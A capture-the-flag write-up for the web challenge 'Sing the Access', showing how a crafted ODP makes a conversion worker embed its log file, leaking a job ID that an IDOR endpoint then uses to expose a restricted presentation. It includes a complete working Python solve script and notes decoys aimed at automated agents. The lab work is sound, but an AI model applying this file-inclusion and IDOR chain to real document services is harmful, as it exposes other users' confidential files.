# Sing the Access — web (id 68, docker)

Sing the Access is a web challenge by bl0rph, of type docker: you start an instance via `POST /api/v1/container` and track its status with `/api/v1/docker_status?challenge_id=68`. The description is short:

> whoever keeps uploading the company presentations to random online converters please stop

The `dist.zip` archive provides the source code of the Flask application "Ghostwriter", a document workspace where users upload ODP/PPTX presentations, share them, and a conversion worker turns files from one format to the other while producing downloadable artifacts. A demo account is shown on the `/session` page: `yacine.b@shellmates.club` for the email and `ghostwriter` for the password.

## Ghostwriter and Sarah's locked document

In `app/config.py`, the copy watermark is built from the flag:

```python
COPY_WATERMARK = _watermark("GW_FLAG", "flag.txt", "GW-WATERMARK-UNSET-LOCAL-BUILD")
```

So the watermark is what we are after. In `app/seed.py`, the restricted deck `bureau-closed-session.odp`, owned by Sarah Meziane, contains on slide 6:

```python
f"Copy watermark: {config.COPY_WATERMARK}"
```

That is the target: read this restricted document, even though our user Yacine has no rights on it (`visibility = "restricted"`, so `permissions_for()` returns an empty set). At startup, `seed.py` creates two pending conversion jobs: one from Yacine on his public deck, and more importantly one from Sarah on `bureau-closed-session.odp`. The worker processes them and stores a `bureau-closed-session.pptx` artifact.

A second, quieter path opens the door. The endpoint `GET /api/conversions/<job_id>/result` in `app/api/conversions.py` is supposed to serve the result only to the requester, but it only checks the workspace:

```python
job = models.job(conn, job_id)
if job is None or job["workspace_id"] != user["workspace_id"]:
    return api_error("job_not_found", ...)
```

That is an IDOR: any member of the workspace can download the result of another member's job if they know its `job_id`. We still need to find Sarah's job ID.

## Hijacking the worker's media resolver

The conversion worker writes its log to `/srv/worker/var/log/conversion.log` (as seen in `app/worker/namespace.py`). The resource resolver (`app/worker/resolver.py`) resolves media references from a deck **under the worker root**, `/srv/worker`, including absolute paths. A reference to `/var/log/conversion.log` therefore points to `/srv/worker/var/log/conversion.log`, and the file gets embedded in the converted PPTX with `resolution = worker-resource`.

The log contains lines such as:

```text
... job=job_u94vv2fff8mm claimed requester=s.meziane@shellmates.club source=bureau-closed-session.odp odp->pptx
```

That gives us Sarah's `job_id`; the IDOR then lets us download her converted PPTX and read slide 6.

Worth noting along the way: the application contains invisible decoys made of Unicode *Tags* characters on some pages (`/overview`, `/settings`, announcements), plus a fake `/internal/pipeline-selftest-c41d9a` endpoint that explicitly says "Nothing here is part of the challenge". These are traps for automated agents; the real flag is in the restricted document.

## The solve script

The script `challenges/web/sing-the-access/solve.py` does the entire chain. It logs in with the demo account, crafts a minimal ODP containing `<anim:audio xlink:href="/var/log/conversion.log"/>` (the zip archive has an uncompressed `mimetype` entry and a `content.xml` declaring that audio reference), uploads it via `POST /api/documents`, requests an ODP → PPTX conversion via `POST /api/conversions` with `{"document_id": ..., "target_format": "pptx"}`, waits for the job to finish, downloads the artifact from `/api/artifacts/<art_id>/content`, opens the PPTX zip and reads `ppt/media/conversion.log`. It then extracts Sarah's `job_id` with a regex, calls the vulnerable `/api/conversions/<job_id>/result` endpoint, opens the retrieved PPTX and searches the slide XML for the flag.

```python
#!/usr/bin/env python3
"""Sing the Access (id 68) — solveur.

1. Connexion avec le compte demo affiche sur /session.
2. Upload d'un ODP contenant une reference audio absolue /var/log/conversion.log.
   Le worker de conversion resout les references sous /srv/worker et embarque
   le fichier dans le PPTX de sortie (diagnostics/artefact).
3. On lit le log du worker pour recuperer le job de Sarah Meziane sur le deck
   restreint bureau-closed-session.odp.
4. GET /api/conversions/<job_id>/result ne verifie que workspace_id (pas le
   demandeur) : IDOR qui telecharge le PPTX converti du deck restreint, dont la
   slide 6 contient le flag (Copy watermark).
"""
import io, json, re, sys, time, zipfile
import requests, urllib3
urllib3.disable_warnings()

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://id2a1si6sh37n8k4wvhlem-web-sing-the-access.instances.bsides.shellmates.club"
MIMETYPE = "application/vnd.oasis.opendocument.presentation"

def make_odp(refs, title="log probe"):
    ns = ('xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
          'xmlns:draw="urn:oasis:names:tc:opendocument:xmlns:drawing:1.0" '
          'xmlns:presentation="urn:oasis:names:tc:opendocument:xmlns:presentation:1.0" '
          'xmlns:anim="urn:oasis:names:tc:opendocument:xmlns:animation:1.0" '
          'xmlns:smil="urn:oasis:names:tc:opendocument:xmlns:smil-compatible:1.0" '
          'xmlns:xlink="http://www.w3.org/1999/xlink" '
          'xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0"')
    refs_xml = "".join(
        f'<anim:par smil:begin="indefinite"><anim:audio xlink:href="{r}" xlink:type="simple" '
        f'xlink:show="embed" xlink:actuate="onLoad" anim:audio-level="1"/></anim:par>' for r in refs)
    content = f'''<?xml version="1.0" encoding="UTF-8"?>
<office:document-content {ns} office:version="1.3"><office:body><office:presentation>
<draw:page draw:name="page1"><draw:frame presentation:class="title"><draw:text-box><text:p>{title}</text:p></draw:text-box></draw:frame>
<anim:par presentation:node-type="timing-root"><anim:seq presentation:node-type="main-sequence">{refs_xml}</anim:seq></anim:par>
</draw:page></office:presentation></office:body></office:document-content>'''
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr(zipfile.ZipInfo("mimetype"), MIMETYPE, compress_type=zipfile.ZIP_STORED)
        z.writestr("content.xml", content)
    return buf.getvalue()

def req(s, method, path, **kw):
    for i in range(15):
        try:
            return s.request(method, BASE + path, timeout=20, **kw)
        except Exception:
            time.sleep(0.3 * (i + 1))
    raise RuntimeError("network error")

s = requests.Session(); s.verify = False; s.headers.update({"Connection": "close"})
req(s, "GET", "/session")
r = req(s, "POST", "/session", data={"email": "yacine.b@shellmates.club", "password": "ghostwriter"}, allow_redirects=False)
print("[*] login:", r.status_code, r.headers.get("Location"))

r = req(s, "POST", "/api/documents", files={"file": ("log-probe.odp", make_odp(["/var/log/conversion.log"]), MIMETYPE)})
print("[*] upload:", r.status_code, r.text[:200])
doc_id = r.json()["id"]

r = req(s, "POST", "/api/conversions", json={"document_id": doc_id, "target_format": "pptx"})
print("[*] conversion:", r.status_code, r.text[:200])
job_id = r.json()["id"]
for _ in range(100):
    j = req(s, "GET", f"/api/conversions/{job_id}").json()
    if j["status"] in ("succeeded", "failed"):
        break
    time.sleep(0.2)
print("[*] job:", j["status"], j.get("error"))
assert j["status"] == "succeeded", j

art_id = j["artifacts"][-1]["id"]
data = req(s, "GET", f"/api/artifacts/{art_id}/content").content
z = zipfile.ZipFile(io.BytesIO(data))
log = z.read(next(n for n in z.namelist() if n.endswith("conversion.log"))).decode("utf-8", "replace")
print("---- worker log ----")
print(log)
m = re.findall(r"job=(job_[a-z0-9]+) claimed requester=s\.meziane@shellmates\.club source=bureau-closed-session\.odp", log)
assert m, "job de Sarah introuvable dans le log"
sarah_job = m[-1]
print("[*] IDOR sur le job de Sarah:", sarah_job)
rr = req(s, "GET", f"/api/conversions/{sarah_job}/result")
print("[*] result:", rr.status_code, len(rr.content))
z2 = zipfile.ZipFile(io.BytesIO(rr.content))
allxml = b"".join(z2.read(n) for n in z2.namelist() if n.endswith(".xml"))
flag = re.search(rb"shellmates\{[^}]+\}", allxml)
print("[+] FLAG:", flag.group(0).decode() if flag else "introuvable")
```

## The worker log and the restricted document

On the HTTP side, the upload looks like this:

```http
POST /api/documents
Content-Type: multipart/form-data

file=@log-probe.odp
```

The log retrieved from our own converted PPTX notably contains:

```text
2026-12-17T19:37:32+00:00 [info] job=job_zicjyr62c2ky claimed requester=yacine.b@shellmates.club source=media-showcase.odp odp->pptx
2026-12-17T19:37:32+00:00 [info] job=job_u94vv2fff8mm claimed requester=s.meziane@shellmates.club source=bureau-closed-session.odp odp->pptx
2026-12-17T19:37:32+00:00 [info] job=job_u94vv2fff8mm succeeded embedded=0/0
```

We then call the IDOR endpoint:

```http
GET /api/conversions/job_u94vv2fff8mm/result
```

The response is an 11,615-byte PPTX. In `ppt/slides/slide6.xml` we read:

```text
Document control
Classification: bureau only, sharing disabled in Ghostwriter
Copy watermark: shellmates{GH0STWR1T3R_SA1D_Y0UR_D0CUM3NTS_W3R3_C0NF1D3NT1AL}
Delete your local copy after the meeting
```

The resulting flag is:

```text
shellmates{GH0STWR1T3R_SA1D_Y0UR_D0CUM3NTS_W3R3_C0NF1D3NT1AL}
```
